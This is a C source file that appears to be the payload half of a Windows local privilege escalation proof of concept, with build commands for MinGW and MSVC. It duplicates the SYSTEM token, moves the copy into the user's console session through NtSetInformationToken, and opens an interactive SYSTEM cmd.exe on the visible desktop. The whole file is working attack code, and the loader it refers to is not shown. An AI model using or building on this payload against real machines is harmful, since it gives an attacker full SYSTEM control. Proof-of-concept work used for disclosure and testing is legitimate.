/*
 * payload.c - SYSTEM proof-of-execution payload for the LPE PoC.
 *
 * The user-mode loader stages this image in place of an executable that the
 * logon screen (or a service) starts, so it is launched by the OS as
 * NT AUTHORITY\SYSTEM. On execution it does exactly one thing: open an
 * interactive cmd.exe on the active console session.
 *
 * It duplicates the SYSTEM token, moves the copy to the console session
 * (NtSetInformationToken/TokenSessionId, which needs SeTcbPrivilege - SYSTEM
 * holds it) and calls CreateProcessAsUser so the shell lands on the visible
 * desktop. If that fails it falls back to a plain CreateProcess in the
 * current session.
 *
 * Build:  x86_64-w64-mingw32-gcc -O2 -Wall -o payload.exe payload.c -ladvapi32
 * MSVC:   cl /W3 /O2 payload.c advapi32.lib
 */
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <stdint.h>

/* TOKEN_SESSION_ID class value, as a literal so the build does not depend on
 * the enum being present/complete in every windows.h version. */
#define TOK_SESSION 12

typedef DWORD (WINAPI *WTS_CONSOLE_FN)(void);
typedef LONG  (WINAPI *NT_SET_TOKEN_FN)(HANDLE, ULONG, PVOID, ULONG);

static void spawn_console_shell(void)
{
    HANDLE tok = NULL, prim = NULL;
    PROCESS_INFORMATION pi;
    STARTUPINFOA si;
    DWORD cur = 0, console = 0xFFFFFFFFu;

    if (!OpenProcessToken(GetCurrentProcess(),
                          TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY, &tok))
        return;
    if (!DuplicateTokenEx(tok,
                          TOKEN_QUERY | TOKEN_ASSIGN_PRIMARY | TOKEN_IMPERSONATE,
                          NULL, SecurityImpersonation, TokenPrimary, &prim)) {
        CloseHandle(tok);
        return;
    }
    ProcessIdToSessionId(GetCurrentProcessId(), &cur);

    WTS_CONSOLE_FN wts = (WTS_CONSOLE_FN)(uintptr_t)
        GetProcAddress(GetModuleHandleA("kernel32.dll"), "WTSGetActiveConsoleSessionId");
    if (wts) console = wts();

    /* Move the SYSTEM primary token into the user's console session so the
     * shell lands on the visible desktop (SeTcbPrivilege: SYSTEM holds it). */
    if (console != 0xFFFFFFFFu && console != cur) {
        NT_SET_TOKEN_FN setinf = (NT_SET_TOKEN_FN)(uintptr_t)
            GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtSetInformationToken");
        if (setinf) setinf(prim, TOK_SESSION, &console, sizeof console);
    }

    memset(&si, 0, sizeof si);
    si.cb = sizeof si;
    si.lpDesktop = "winsta0\\default";
    memset(&pi, 0, sizeof pi);
    BOOL ok = CreateProcessAsUserA(prim, "C:\\Windows\\System32\\cmd.exe",
               "C:\\Windows\\System32\\cmd.exe /K title [SYSTEM] LPE PoC",
               NULL, NULL, FALSE, CREATE_NEW_CONSOLE | CREATE_NEW_PROCESS_GROUP,
               NULL, NULL, &si, &pi);
    if (ok) {
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    } else if (CreateProcessA("C:\\Windows\\System32\\cmd.exe",
               "cmd /K title [SYSTEM] LPE PoC", NULL, NULL, FALSE,
               CREATE_NEW_CONSOLE, NULL, NULL, &si, &pi)) {
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
    CloseHandle(prim);
    CloseHandle(tok);
}

int main(void)
{
    spawn_console_shell();
    Sleep(1500);            /* grace period for the detached shell */
    return 0;
}
